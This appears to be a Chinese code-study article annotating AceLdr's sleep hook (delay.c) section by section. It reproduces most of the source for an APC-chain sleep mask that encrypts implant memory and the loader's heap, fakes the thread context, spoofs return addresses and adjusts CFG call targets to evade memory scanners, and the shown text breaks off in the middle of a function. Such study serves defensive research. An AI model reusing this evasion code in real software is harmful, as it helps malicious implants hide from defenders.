# AceLdr 源码逐段注释：十步 APC 睡眠链（`src/hooks/delay.c`）

本文对照库内原文 `上游原文/AceLdr/`（上游 `kyleavery/AceLdr` 提交 `6ab821a01a4da8bc03c041a6f1c4e2678758db13`，MIT），按执行顺序拆 `src/hooks/delay.c`（495 行）及被它调用的 `src/util.c`、`src/hooks/heap.c`、`src/asm/misc.asm`、`src/asm/spoof.asm` 相关片段，并补写中文注释。代码块是原文，行号指 `delay.c` 自身行号。机制背景见 [机制与源码拆解.md](../机制与源码拆解.md) 第 4 节。

AceLdr 的 `Sleep_Hook` 不是“在当前线程上排 APC”，而是新开一条挂起线程 `WaitThd`，把十条 `NtContinue` APC 排在它上面，每条 APC 用一份 `CONTEXT` 调一个系统函数；链的中间用 `WaitForSingleObjectEx(OrigThd, ms, FALSE)` 让“原线程”自己睡着，而 `OrigThd` 此时被换成了假上下文。

## 1. `src/hooks/delay.c` 第 1–10 行：文件头与常量

原文：`上游原文/AceLdr/src/hooks/delay.c:1-10`。

```c
//
// https://github.com/SecIdiot/FOLIAGE
//


#include "hooks.h"

#define KEY_SIZE 16
#define KEY_VALS "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ123456789"
```

注释：

- 第 1–3 行把 FOLIAGE 标为来源：`delay.c` 的线程/APC 骨架（新建挂起线程、逐条 `NtQueueApcThread(NtContinue, ctx)`、`NtAlertResumeThread` 启动）照搬 Foliage，区别是 Foliage 用 `\Device\KsecDD` 的 IOCTL 加密，这里换成 `SystemFunction032`。
- 第 8 行 `KEY_SIZE 16`：RC4 的密钥长度；第 9 行 `KEY_VALS` 是一个 61 字符表（26 小写 + 26 大写 + 9 个数字），后面 `generateEncryptionKey` 用 `Seed % 61` 从这里取字符。

## 2. `src/hooks/delay.c` 第 12–73 行：`API` 结构

原文：`上游原文/AceLdr/src/hooks/delay.c:12-73`。

```c
typedef struct {
    struct
    {
        D_API( LdrGetProcedureAddress );
        D_API( LdrLoadDll );
        D_API( LdrUnloadDll );
        D_API( NtAlertResumeThread );
        D_API( NtClose );
        D_API( NtContinue );
        D_API( NtCreateEvent );
        D_API( NtCreateThreadEx );
        D_API( NtGetContextThread );
        D_API( NtOpenThread );
        D_API( NtProtectVirtualMemory );
        D_API( NtQueryInformationProcess );
        D_API( NtQueueApcThread );
        D_API( NtSetContextThread );
        D_API( NtSignalAndWaitForSingleObject );
        D_API( NtTerminateThread );
        D_API( NtTestAlert );
        D_API( NtWaitForSingleObject );
        D_API( RtlAllocateHeap );
        D_API( RtlExitUserThread );
        D_API( RtlFreeHeap );
        D_API( RtlInitAnsiString );
        D_API( RtlInitUnicodeString );
        D_API( RtlRandomEx );
        D_API( RtlUserThreadStart );
        D_API( RtlWalkHeap );

    } ntdll;

    struct
    {
        D_API( SetProcessValidCallTargets );

    } kb;

    struct
    {
        D_API( WaitForSingleObjectEx );

    } k32;
    
    struct
    {
        D_API( SystemFunction032 );

    } advapi;

    HANDLE   hNtdll;
    HANDLE   hK32;
    HANDLE   hAdvapi;
    ULONG    szNtdll;

    PVOID    Buffer;
    ULONG    Length;
    NTSTATUS CFG;
    DWORD    dwMilliseconds;
    UCHAR    enckey[KEY_SIZE];

} API, *PAPI;
```

注释：

- `D_API(...)` 宏（定义在上游 `src/include.h`，本库未归档）把每个字段声明成一个函数指针；`ntdll` 组 26 项、`kb` 组 1 项、`k32` 组 1 项、`advapi` 组 1 项。这些名字对应 `resolveSleepHookFunctions` 里逐个 `FindFunction(module, hash)` 的筛选。
- 关注点：`NtContinue`（10 条 APC 的“载体”）、`NtQueueApcThread`（入队）、`NtAlertResumeThread`（启动挂起线程并派发 APC）、`NtSignalAndWaitForSingleObject`（置信号 + 等线程结束）、`NtTestAlert`（每条 APC 返回后的接力点）、`RtlUserThreadStart`（新线程的入口点基址）、`RtlWalkHeap`（堆加密遍历）。
- 第 62–65 行 `hNtdll/hK32/hAdvapi/szNtdll` 保存模块基址与 ntdll 的 `SizeOfImage`（`FindGadget` 扫 ntdll 的搜索长度）。
- 第 67–68 行 `Buffer`/`Length`：要改保护、要加密的“载荷区”，来自 `Stub` 结构（第 475–476 行）。
- 第 69 行 `CFG`：字段存在但下文未用（`isCFGEnforced` 的结果只作函数内部判断，不写回这里）；第 71 行 `enckey[16]`：`generateEncryptionKey` 生成的 RC4 密钥。

## 3. `src/hooks/delay.c` 第 76–127 行：CFG 检查与合法调用目标注册

原文：`上游原文/AceLdr/src/hooks/delay.c:76-127`。

```c
SECTION( D ) BOOL isCFGEnforced( PAPI pApi )
{
    EXTENDED_PROCESS_INFORMATION PrInfo = { 0 };

    if( pApi->ntdll.NtQueryInformationProcess && pApi->kb.SetProcessValidCallTargets )
    {
        PrInfo.ExtendedProcessInfo = ProcessControlFlowGuardPolicy;
        PrInfo.ExtendedProcessInfoBuffer = 0;

        if( pApi->ntdll.NtQueryInformationProcess( ( ( HANDLE )-1 ), ProcessCookie | ProcessUserModeIOPL, &PrInfo, sizeof( PrInfo ), NULL ) == STATUS_SUCCESS )
        {
            return TRUE;
        };
    };

    return FALSE;
};

SECTION( D ) NTSTATUS setValidCallTargets( PAPI pApi, HANDLE module, LPVOID funcPtr )
{
    NTSTATUS                Status = STATUS_SUCCESS;
    PIMAGE_DOS_HEADER       DosHdr = NULL;
    PIMAGE_NT_HEADERS       NtsHdr = NULL;
    SIZE_T                  Length = 0;           
    CFG_CALL_TARGET_INFO    CfInfo = { 0 };

    if( isCFGEnforced( pApi ) )
    {
        DosHdr = C_PTR( module );
        NtsHdr = C_PTR( U_PTR( DosHdr ) + DosHdr->e_lfanew );
        Length = NtsHdr->OptionalHeader.SizeOfImage;
        Length = ( Length + 0x1000 - 1 ) &~ ( 0x1000 - 1 );

        CfInfo.Flags  = CFG_CALL_TARGET_VALID;
        CfInfo.Offset = U_PTR( funcPtr ) - U_PTR( module );
        Status = pApi->kb.SetProcessValidCallTargets( ( ( HANDLE )-1 ), module, Length, 1, &CfInfo ) ? STATUS_SUCCESS : NtCurrentTeb()->LastErrorValue;
    };

    return Status;
};

SECTION( D ) VOID handleCFG( PAPI pApi )
{
    setValidCallTargets( pApi, pApi->hK32, C_PTR( pApi->k32.WaitForSingleObjectEx ) );
    setValidCallTargets( pApi, pApi->hNtdll, C_PTR( pApi->ntdll.NtContinue ) );
    setValidCallTargets( pApi, pApi->hNtdll, C_PTR( pApi->ntdll.NtGetContextThread ) );
    setValidCallTargets( pApi, pApi->hNtdll, C_PTR( pApi->ntdll.NtProtectVirtualMemory ) );
    setValidCallTargets( pApi, pApi->hNtdll, C_PTR( pApi->ntdll.NtSetContextThread ) );
    setValidCallTargets( pApi, pApi->hNtdll, C_PTR( pApi->ntdll.NtTestAlert ) );
    setValidCallTargets( pApi, pApi->hNtdll, C_PTR( pApi->ntdll.NtWaitForSingleObject ) );
    setValidCallTargets( pApi, pApi->hNtdll, C_PTR( pApi->ntdll.RtlExitUserThread ) );
};
```

注释：

- `isCFGEnforced` 第 82–85 行：先把 `PrInfo.ExtendedProcessInfo` 设为 `ProcessControlFlowGuardPolicy`、`ExtendedProcessInfoBuffer = 0`，再以信息类 `ProcessCookie | ProcessUserModeIOPL` 调 `NtQueryInformationProcess(-1, ..., &PrInfo, sizeof(PrInfo), NULL)`（`ProcessCookie=36`、`ProcessUserModeIOPL=4`，合起来 0x24）——返回 `STATUS_SUCCESS` 即视为“CFG 已启用”。这是启发式判断，不保证精确。
- `setValidCallTargets` 第 104–110 行：从模块 PE 头取 `SizeOfImage` 并向上取整到 `0x1000`；`CfInfo.Offset = funcPtr - module`、`Flags = CFG_CALL_TARGET_VALID`（1）；调 `SetProcessValidCallTargets(-1, module, Length, 1, &CfInfo)`。**粒度是整个模块**：每次注册都会把该模块全部位图按这一项修改，8 次调用的 `Length` 都是整张模块。
- `handleCFG` 列出 8 个会被 CFG 拦的间接落点：`WaitForSingleObjectEx`（Kernel32 的导出，非 kernelbase）、7 个 ntdll 函数。`SystemFunction032` 与 `Advapi32` 没进列表——`SystemFunction032` 的地址经 `GetProcAddress` 拿到，调用方式是 `Contexts[c]->Rip = ...` 直接跳转（`NtContinue` 是内核的上下文恢复，不走用户态 CFG 的检查点），所以它不需要注册；真正会在 CFG 检查点出现的是 `NtTestAlert`/`NtContinue`/`WaitForSingleObjectEx` 等由“间接地址”发起的调用路径。

## 4. `src/hooks/delay.c` 第 129–189 行：排队、上下文分配、造栈

原文：`上游原文/AceLdr/src/hooks/delay.c:129-189`。

```c
SECTION( D ) NTSTATUS queueAPCs( PAPI pApi, PCONTEXT* contexts, HANDLE hThread )
{
    NTSTATUS Status;
    for( int i = 9; i >= 0; i-- )
    {
        Status = pApi->ntdll.NtQueueApcThread( hThread, C_PTR( pApi->ntdll.NtContinue ), contexts[i], NULL, NULL );
        if( Status != STATUS_SUCCESS )
        {
            break;
        };
    };

    return Status;
};

SECTION( D ) VOID initContexts( PAPI pApi, PCONTEXT* contexts )
{
    PVOID hProcessHeap = NtCurrentTeb()->ProcessEnvironmentBlock->ProcessHeap;

    for( int i = 13; i >= 0; i-- )
    {
        contexts[i] = ( PCONTEXT )C_PTR( SPOOF( pApi->ntdll.RtlAllocateHeap, pApi->hNtdll, pApi->szNtdll, hProcessHeap, C_PTR( HEAP_ZERO_MEMORY ), C_PTR( sizeof( CONTEXT ) ) ) );
        if( i < 10 )
        {
            *contexts[i] = *contexts[11];
        };
        contexts[i]->ContextFlags = CONTEXT_FULL;
    };
}; 

SECTION( D ) VOID freeContexts( PAPI pApi, PCONTEXT* contexts )
{
    PVOID hProcessHeap = NtCurrentTeb()->ProcessEnvironmentBlock->ProcessHeap;

    for( int i = 0; i < 13; i++ )
    {
        if( contexts[i] )
        {
            SPOOF( pApi->ntdll.RtlFreeHeap, pApi->hNtdll, pApi->szNtdll, hProcessHeap, 0, contexts[i] );
        };
    };
}; 

SECTION( D ) VOID startSleepChain( PAPI pApi, HANDLE hThread, HANDLE hEvent )
{
    ULONG outSuspendCount  = 0;

    if( pApi->ntdll.NtAlertResumeThread( hThread, &outSuspendCount ) == STATUS_SUCCESS )
    {
        pApi->ntdll.NtSignalAndWaitForSingleObject( hEvent, hThread, TRUE, NULL );
    };
};

SECTION( D ) VOID addCommonStackData( PAPI pApi, PCONTEXT* contexts )
{
    for( int i = 0; i < 10; i++ )
    {
        contexts[i]->Rsp = U_PTR( contexts[11]->Rsp - ( 0x1000 * ( i + 1 ) ) );
        *( ULONG_PTR * )( contexts[i]->Rsp + 0x00 ) = ( ULONG_PTR ) pApi->ntdll.NtTestAlert;
    };
};
```

注释：

- `queueAPCs` 第 132–138 行按 `i = 9, 8, …, 0` 入队。`NtQueueApcThread(Thread, ApcRoutine, ApcArgument1, ApcArgument2, ApcArgument3)` 把“调用 `NtContinue(Argument1, Argument2, Argument3)`”入队，即 `Argument1 = contexts[i]`、`Argument2 = Argument3 = NULL`。APC 队列是 FIFO，故执行次序是 9 → 0：**数组号递减的顺序就是入队顺序**，也是执行顺序，读代码时不要把 `i--` 误当成倒序执行。
- `initContexts` 第 148–156 行：数组 `PCONTEXT Contexts[13]`（`delayExec` 第 241 行声明），下标含义 `0–9`=APC 上下文、`10`=原线程上下文、`11`=`WaitThd` 上下文、`12`=假上下文。分配顺序 13→0，`i < 10` 时把 `contexts[11]` 复制进来——**但此时 `contexts[11]` 刚从 `RtlAllocateHeap` 得到，还是零**（`CONTEXT_FULL` 只是标志位）；真正的填充发生在第 265 行 `NtGetContextThread(WaitThd, Contexts[11])`，而 `contexts[0..9]` 的 `Rsp`/`Rip` 字段在 `delayExec` 的 `Contexts[c]->...` 里逐条覆盖，其余寄存器（如 `Rax`、标志位、`EFlags`）沿用这份零模板。这个顺序依赖“每个 APC 都只返回 `NtTestAlert`，不依赖未初始化寄存器”。
- `SPOOF(...)`（第 150、167 行）：`SPOOF` 宏在上游仓库 `src/include.h`（本库未归档）中定义，展开为“设 `rax=Setup` 后 `call Spoof`”。`src/asm/spoof.asm:14-26` 的 `Spoof` 先 `pop r11`（返回地址）并 `add rsp,8`，再从 `[rsp+24]`（栈上 `rax` 参数位置）取 `Setup` 指针，把 `Setup` 首槽里的返回地址拷到 `[rsp]`、`r11` 存入 `Setup+8`、`rbx` 存入 `Setup+16`，把 `Setup` 首槽改写为 `fixup` 的地址，最后 `jmp r10` 到真正目标；目标返回时落到 `fixup`（`spoof.asm:28-32`），恢复 `rbx` 并经 `Setup+8`（原返回地址）跳回。效果是**目标函数看到的返回地址是 `fixup`（AceLdr 模块内）而不是 `delay.c` 的调用点**，逃避按返回地址归因的扫描（`delay.c:281` 注释称为“Patriot”）。`spoof.asm:2` 注释给出该手法的公开出处。
- `startSleepChain`：`NtAlertResumeThread(WaitThd, &outSuspendCount)` 把 `CREATE_SUSPENDED` 的 `WaitThd` 恢复并立刻让它进入用户态；`NtSignalAndWaitForSingleObject(SyncEvt, WaitThd, TRUE, NULL)` 先置 `SyncEvt`（放行 APC 9 的 `NtWaitForSingleObject`），再等 `WaitThd` 结束（`Alertable=TRUE`）。**如果 `NtAlertResumeThread` 失败，函数不会置信号**——`cleanup` 里 `NtTerminateThread` 收拾。
- `addCommonStackData` 第 184–188 行：对 0..9 每个上下文取 `contexts[11]->Rsp`（挂起线程的初始 `Rsp`，即线程栈顶附近）减 `0x1000*(i+1)`，写 `[Rsp] = NtTestAlert`。这样每条 APC 的“函数返回”都落到 `NtTestAlert`：它把 APC 队列里下一条派发出来；同时每条 APC 各占一个 4 KB 间隔的栈槽，避免相邻 APC 互相覆盖。这是 `createSleepThread` 把 `StackSize` 设成 `0x01FFFFFF`（约 32 MB 提交/512 MB 保留）的原因——10 个 4 KB 槽只是其中很小一部分，主要为了 `RtlUserThreadStart` 的栈初始化成功。

## 5. `src/hooks/delay.c` 191–230 行：线程与入口

原文：`上游原文/AceLdr/src/hooks/delay.c:191-230`。

```c
SECTION( D ) NTSTATUS openOriginalThread( PAPI pApi, PHANDLE thread )
{
    NTSTATUS            Status  = STATUS_SUCCESS;
    CLIENT_ID           Cid     = { 0 };
    OBJECT_ATTRIBUTES   ObjAddr = { 0 };

    Cid.UniqueProcess = 0;
    Cid.UniqueThread = NtCurrentTeb()->ClientId.UniqueThread;
    ObjAddr.Length = sizeof( ObjAddr );
    
    Status = pApi->ntdll.NtOpenThread( thread, THREAD_ALL_ACCESS, &ObjAddr, &Cid );

    return Status;
};

SECTION( D ) NTSTATUS createSleepThread( PAPI pApi, PHANDLE thread )
{
    NTSTATUS Status = STATUS_SUCCESS;
    PVOID    StartAddress = C_PTR( pApi->ntdll.RtlUserThreadStart + 0x21 );
    SIZE_T   StackSize = 0x01FFFFFF;

    Status = pApi->ntdll.NtCreateThreadEx( thread, THREAD_ALL_ACCESS, NULL, ( HANDLE )-1, StartAddress, NULL, TRUE, 0, StackSize, StackSize, NULL );

    return Status;
};

SECTION( D ) NTSTATUS setupThreads( PAPI pApi, PHANDLE originalThd, PHANDLE sleepThd )
{    
    NTSTATUS Status = STATUS_SUCCESS;

    Status = openOriginalThread( pApi, originalThd );
    if( Status != STATUS_SUCCESS )
    {
        return Status;
    };

    Status = createSleepThread( pApi, sleepThd );

    return Status;
};
```

注释：

- `openOriginalThread` 第 197–201 行：`Cid.UniqueProcess = 0`、`UniqueThread = 当前线程的 TEB ClientId`，用 `NtOpenThread(THREAD_ALL_ACCESS, ..., &Cid)` 打开**自己**的线程对象；用途是稍后 `NtGetContextThread`/`NtSetContextThread`/`WaitForSingleObjectEx` 都以这个句柄为目标。
- `createSleepThread` 第 209–212 行：`StartAddress = RtlUserThreadStart + 0x21`——跳过 `RtlUserThreadStart` 的序言，直接落在它调 `RtlUserThreadStart` 入口函数之后的那条 `call` 指令之后的位置。这是 x64 上常见的“从线程中间切入”写法（`RtlUserThreadStart` 需要 `NtCurrentTeb()->StartAddress` 里的真实入口；这里 `StartAddress` 传 `NULL`、`lpParameter` 传 `NULL`，所以线程入口实际是 ntdll 内部的“已初始化”点，`WaitThd` 只作为“空转的 APC 载体”）。`CREATE_SUSPENDED = TRUE`（第 212 行第 7 个参数），以便先 `NtGetContextThread` 再 `NtAlertResumeThread`。`StackSize = 0x01FFFFFF` 传给 `ZeroBits=0, MaximumStackSize=0x01FFFFFF, CommittedStackSize=0x01FFFFFF`（按 `NtCreateThreadEx` 参数顺序）。
- `setupThreads` 依次取 `OrigThd` 和 `WaitThd`；任一步失败即返回非 `STATUS_SUCCESS`，`delayExec` 的 `CHECKERR` 会 `goto cleanup`。

## 6. `src/hooks/delay.c` 第 232–338 行：`delayExec` 的十条 APC

原文：`上游原文/AceLdr/src/hooks/delay.c:232-338`。

```c
SECTION( D ) VOID delayExec( PAPI pApi )
{
    #define CHECKERR( status )  if( status != STATUS_SUCCESS ) { goto cleanup; };

    NTSTATUS    Status  = 0;
    HANDLE      SyncEvt = NULL;
    HANDLE      WaitThd = NULL;
    HANDLE      OrigThd = NULL;
    ULONG       OldProt = 0;
    PCONTEXT    Contexts[13]; // APC CTXs 0-9, Original CTX, Sleep CTX, Fake CTX
    UCHAR       EmptyStk[256];
    USTRING     S32Key;
    USTRING     S32Data;
    PVOID       Trampoline;

    RtlSecureZeroMemory( &Contexts, sizeof( Contexts ) );
    RtlSecureZeroMemory( &EmptyStk, sizeof( EmptyStk ) );
    
    handleCFG( pApi );

    S32Key.len = S32Key.maxlen = KEY_SIZE;
    S32Key.str = pApi->enckey;
    S32Data.len = S32Data.maxlen = pApi->Length;
    S32Data.str = ( PBYTE )( pApi->Buffer );

    Status = setupThreads( pApi, &OrigThd, &WaitThd );
    CHECKERR( Status );
    
    Status = pApi->ntdll.NtCreateEvent( &SyncEvt, EVENT_ALL_ACCESS, NULL, 1, FALSE );
    CHECKERR( Status );

    initContexts( pApi, Contexts );

    Status = pApi->ntdll.NtGetContextThread( WaitThd, Contexts[11] );
    CHECKERR( Status );

    addCommonStackData( pApi, Contexts );
    Trampoline = FindGadget( pApi->hNtdll, pApi->szNtdll );

    Contexts[12]->Rip = U_PTR( pApi->ntdll.RtlUserThreadStart + 0x21 );
    Contexts[12]->Rsp = U_PTR( &EmptyStk );

    DWORD c = 9; 
    Contexts[c]->Rip = U_PTR( pApi->ntdll.NtWaitForSingleObject );
    Contexts[c]->Rcx = U_PTR( SyncEvt );
    Contexts[c]->Rdx = U_PTR( FALSE );
    Contexts[c]->R8  = U_PTR( NULL );
    
    c--;
    Contexts[c]->Rip = U_PTR( Trampoline ); // JMP RBX Trampoline to Evade Patriot
    Contexts[c]->Rbx = U_PTR( &pApi->ntdll.NtProtectVirtualMemory );
    Contexts[c]->Rcx = U_PTR( ( HANDLE )-1 );
    Contexts[c]->Rdx = U_PTR( &pApi->Buffer );
    Contexts[c]->R8  = U_PTR( &pApi->Length );
    Contexts[c]->R9  = U_PTR( PAGE_READWRITE );
    *( ULONG_PTR * )( Contexts[c]->Rsp + 0x28 ) = ( ULONG_PTR )&OldProt;

    c--;
    Contexts[c]->Rip = U_PTR( pApi->advapi.SystemFunction032 );
    Contexts[c]->Rcx = U_PTR( &S32Data );
    Contexts[c]->Rdx = U_PTR( &S32Key );

    c--;
    Contexts[c]->Rip = U_PTR( pApi->ntdll.NtGetContextThread );
    Contexts[c]->Rcx = U_PTR( OrigThd );
    Contexts[c]->Rdx = U_PTR( Contexts[10] ); // Original Context

    c--;
    Contexts[c]->Rip = U_PTR( pApi->ntdll.NtSetContextThread );
    Contexts[c]->Rcx = U_PTR( OrigThd );
    Contexts[c]->Rdx = U_PTR( Contexts[12] ); // Fake Context

    c--;
    Contexts[c]->Rip = U_PTR( pApi->k32.WaitForSingleObjectEx );
    Contexts[c]->Rcx = U_PTR( OrigThd );
    Contexts[c]->Rdx = U_PTR( pApi->dwMilliseconds );
    Contexts[c]->R8 = U_PTR( FALSE );

    c--;
    Contexts[c]->Rip = U_PTR( pApi->advapi.SystemFunction032 );
    Contexts[c]->Rcx = U_PTR( &S32Data );
    Contexts[c]->Rdx = U_PTR( &S32Key );

    c--;
    Contexts[c]->Rip = U_PTR( pApi->ntdll.NtSetContextThread );
    Contexts[c]->Rcx = U_PTR( OrigThd );
    Contexts[c]->Rdx = U_PTR( Contexts[10] ); // Original Context

    c--;
    Contexts[c]->Rip = U_PTR( Trampoline ); // JMP RBX Trampoline to Evade Patriot
    Contexts[c]->Rbx = U_PTR( &pApi->ntdll.NtProtectVirtualMemory );
    Contexts[c]->Rcx = U_PTR( ( HANDLE )-1 );
    Contexts[c]->Rdx = U_PTR( &pApi->Buffer );
    Contexts[c]->R8  = U_PTR( &pApi->Length );
    Contexts[c]->R9  = U_PTR( PAGE_EXECUTE_READWRITE );
    *( ULONG_PTR * )( Contexts[c]->Rsp + 0x28 ) = ( ULONG_PTR )&OldProt;

    c--;
    Contexts[c]->Rip = U_PTR( pApi->ntdll.RtlExitUserThread );
    Contexts[c]->Rcx = U_PTR( NULL );

    Status = queueAPCs( pApi, Contexts, WaitThd );
    CHECKERR( Status );

    startSleepChain( pApi, WaitThd, SyncEvt );

cleanup:
    freeContexts( pApi, Contexts );
    
    if( WaitThd )
    {
        pApi->ntdll.NtTerminateThread( WaitThd, STATUS_SUCCESS );
        pApi->ntdll.NtClose( WaitThd );
    };

    if( OrigThd )
    {
        pApi->ntdll.NtClose( OrigThd );
    };

    if( SyncEvt )
    {
        pApi->ntdll.NtClose( SyncEvt );
    };

    RtlSecureZeroMemory( &S32Data, sizeof( S32Data ) );
    RtlSecureZeroMemory( &S32Key, sizeof( S32Key ) );
};
```

注释：

- 第 252–255 行：`S32Key = {len=maxlen=16, str=enckey}`、`S32Data = {len=maxlen=Length, str=Buffer}`。`USTRING` 是 `SystemFunction032` 的参数结构（`len/maxlen/str`，64 位下 24 字节）。`S32Key.str` 指向 `pApi->enckey`，即调用者栈上 `API Api`（`Sleep_Hook` 第 470 行）；`S32Data.str` 指向 `Stub->Region`。
- 第 265 行 `NtGetContextThread(WaitThd, Contexts[11])` 拿挂起线程的初始上下文（`Rsp` 指向线程栈顶、`Rip` 在 `RtlUserThreadStart+0x21`）。随后 `addCommonStackData` 以它为基准铺 10 条 APC 的栈。
- 第 269 行 `FindGadget(hNtdll, szNtdll)`（`src/util.c:255-266`）在 ntdll 整个映射区里找两字节 `FF 23`（`jmp qword ptr [rbx]`），**没有节边界检查**，可能命中非执行节的数据；运行时若命中只读页会崩。第 281、321 行把 `Contexts[c]->Rip` 指向该 gadget、`Rbx = &NtProtectVirtualMemory`，于是执行到的是 `jmp [rbx]`：间接到 `NtProtectVirtualMemory`，用户态看不到“从 `delay.c` 直接 call 系统函数”的返回地址（注释说“to Evade Patriot”）。代价：CFG 下这条 `jmp` 不是 `call`，注册的位图（`handleCFG` 里只注册了 `NtContinue` 等，没注册 ntdll 全部）不影响 `jmp rbx`，因为 `jmp rbx` 是寄存器间接跳转，CFG 会检查目标是否在 ntdll 的合法范围——`NtProtectVirtualMemory` 在 ntdll 的导出函数里，通常被判合法。
- 第 287、327 行 `*(Contexts[c]->Rsp + 0x28) = &OldProt`：x64 第 5 个参数位于 `[rsp+0x20]`（调用者预留的 shadow space 之上）；此处用 `+0x28` 是因为 `Contexts[c]` 的 `Rsp` 已按 `addCommonStackData` 取到 `[Rsp] = NtTestAlert` 的位置，`NtProtectVirtualMemory` 入口的 `[rsp+0x28]` 对应其第 5 参数（`Rsp` 指向返回地址，偏移 `0x20` 是第 5 个参数槽，但 `NtContinue` 回到函数入口时 `Rsp` 已被 `ret` 弹出 8 字节，故加 `0x28`）。`OldProt` 是 `delayExec` 栈上单个 `ULONG`，8 条链路共用；它在 `startSleepChain` 返回前一直有效（`delayExec` 未返回）。
- 第 290–292 行与 311–313 行：两次 `SystemFunction032(&S32Data, &S32Key)`。RC4 对称，第一次加密、第二次解密；**同一份 `S32Data`/`S32Key` 描述符在两次调用间没有变**，所以中间第 305 行的 `WaitForSingleObjectEx(OrigThd, dwMilliseconds, FALSE)` 就是“休眠窗口”。
- 第 295–302 行（APC 6/5）：`NtGetContextThread(OrigThd, Contexts[10])` 保存原线程上下文；`NtSetContextThread(OrigThd, Contexts[12])` 把原线程上下文换成 `{Rip = RtlUserThreadStart+0x21, Rsp = &EmptyStk, 其余零}`——原线程看起来停在 ntdll 的线程启动点，`Rip` 落在合法模块内，且回到“入口”而不是原用户代码；`EmptyStk` 是 `delayExec` 栈上 256 字节。注意 `NtSetContextThread` 对已运行线程的生效时机：上下文在下一次该线程进入用户态调度时加载；`OrigThd` 此刻由 `WaitForSingleObjectEx`（APC 4）在“等待自己”吗？——不是：`WaitThd` 等 `OrigThd` 的对象信号；`OrigThd` 的上下文已被换过，但因线程不在用户态（它正在调用 `Sleep_Hook`→`delayExec` 的当前线程是 `OrigThd` 本身，被 `WaitForSingleObjectEx` 的交错对它进行上下文设置），真正生效依赖内核调度。静态阅读只能确定代码意图是“隐藏原线程栈”。
- 第 305–308 行（APC 4）：`WaitForSingleObjectEx(OrigThd, dwMilliseconds, FALSE)`——以 `OrigThd` 的线程对象为等待目标、超时 `dwMilliseconds`、**`Alertable = FALSE`**。线程对象在`OrigThd` 退出时才置信号，所以这里实际是“等满 `dwMilliseconds` 或被 `NtTerminateThread` 提前”的定时等待；`StackSize` 大的 `WaitThd` 在这个等待上停到超时，构成休眠窗口。`DelayExecution` 状态/等待状态的可检测性见机制文第 7 节。
- 第 316–318 行（APC 2）：`NtSetContextThread(OrigThd, Contexts[10])` 还原原线程。第 321–327 行（APC 1）：`NtProtectVirtualMemory(..., PAGE_EXECUTE_READWRITE, &OldProt)`。第 330–331 行（APC 0）：`RtlExitUserThread(NULL)` 结束 `WaitThd`。
- 第 333–336 行：`queueAPCs` 一次性入队 10 条（9→0），再 `startSleepChain` 重启 `WaitThd`；执行进程在 `WaitThd` 上，而 `Sleep_Hook` 的调用线程（`OrigThd`）停在 `NtSignalAndWaitForSingleObject(..., TRUE)` 的可警告等待里（`Alertable=TRUE`）直到 `WaitThd` 结束。`WaitThd` 一退出，`NtSignalAndWaitForSingleObject` 返回，`Sleep_Hook` 返回。这是一次 `Sleep_Hook` 的完整往返。
- `cleanup` 第 339–358 行：释放 13 个上下文（`SPOOF` 的 `RtlFreeHeap`）、`NtTerminateThread(WaitThd)` + `NtClose`、关闭 `OrigThd`/`SyncEvt`、清零两个 `USTRING` 描述符。**没有清零 `pApi->enckey`**——那句 `RtlSecureZeroMemory` 清的是 24 字节的 `S32Key` 描述符（`len/maxlen/str`），不是 16 字节密钥本体，密钥留在 `Sleep_Hook` 的 `API Api` 里，直到第 494 行的 `RtlSecureZeroMemory(&Api, sizeof(Api))`。`OrigThd` 的上下文若在 APC 6/2 之间未能恢复（比如中途失败），`OrigThd` 会停在 `NtSetContextThread` 换入的假上下文上。

## 7. `src/hooks/delay.c` 第 361–384 行：堆加密

原文：`上游原文/AceLdr/src/hooks/delay.c:361-384`。

```c
SECTION( D ) VOID encryptHeap( PAPI pApi )
{
    USTRING S32Key;
    USTRING S32Data;
    RTL_HEAP_WALK_ENTRY Entry;

    RtlSecureZeroMemory( &Entry, sizeof( Entry ) );
    S32Key.len = S32Key.maxlen = KEY_SIZE;
    S32Key.str = pApi->enckey;

    while ( NT_SUCCESS( pApi->ntdll.RtlWalkHeap( GetProcessHeap_Hook(), &Entry ) ) )
    {
        if( ( Entry.Flags & RTL_PROCESS_HEAP_ENTRY_BUSY ) != 0 )
        {
            S32Data.len = S32Data.maxlen = Entry.DataSize;
            S32Data.str = ( PBYTE )( Entry.DataAddress );
            pApi->advapi.SystemFunction032( &S32Data, &S32Key );
        };
    };

    RtlSecureZeroMemory( &S32Data, sizeof( S32Data ) );
    RtlSecureZeroMemory( &S32Key, sizeof( S32Key ) );
    RtlSecureZeroMemory( &Entry, sizeof( Entry ) );
};
```

注释：

- `GetProcessHeap_Hook()`（`src/hooks/heap.c:3-6`）返回 `((PSTUB)OFFSET(Stub))->Heap`，即 AceLdr 自己创建并挂在 `Stub` 上的堆，不是进程默认堆。`encryptHeap` 加密的是这个堆里的所有 `BUSY` 条目——AceLdr 的加载器/载荷结构就分配在这里。
- `RtlWalkHeap` 的 `RTL_HEAP_WALK_ENTRY` 可只取到 `DataAddress/DataSize/Flags`（对 `BUSY` 条目）；`SystemFunction032` 对每个块单独做 RC4，密钥同一 `enckey`。由于每块独立密钥流，连续两次调用（`Sleep_Hook` 第 489、491 行）对所有块是 involution。
- 注意遍历与加密交错：每加密一个块就继续走下一个；`RtlWalkHeap` 需要读堆块头，被加密的只有 `DataAddress` 起 `DataSize` 字节，不碰头，因此遍历不受影响。若中途 APC 的另一进程/线程访问堆会读到密文（单线程 PoC 无此问题）。
- 末尾 3 个 `RtlSecureZeroMemory` 清描述符与 `Entry`；密钥 `enckey` 不在这里清。

## 8. `src/hooks/delay.c` 第 386–466 行：解析函数、生成密钥

原文：`上游原文/AceLdr/src/hooks/delay.c:386-466`。

```c
SECTION( D ) NTSTATUS resolveSleepHookFunctions( PAPI pApi )
{
    PPEB                Peb;
    UNICODE_STRING      Uni;
    ANSI_STRING			Str;
    HANDLE              hKb;

    RtlSecureZeroMemory( &Uni, sizeof( Uni ) );
    RtlSecureZeroMemory( &Str, sizeof( Str ) );

    Peb = NtCurrentTeb()->ProcessEnvironmentBlock;

    pApi->hNtdll  = FindModule( H_LIB_NTDLL, Peb, &pApi->szNtdll );
    pApi->hAdvapi = FindModule( H_LIB_ADVAPI32, Peb, NULL );
    pApi->hK32    = FindModule( H_LIB_KERNEL32, Peb, NULL );
    hKb           = FindModule( H_LIB_KERNELBASE, Peb, NULL );

    if( !pApi->hNtdll || !pApi->hK32 || !hKb )
    {
        return -1;
    };

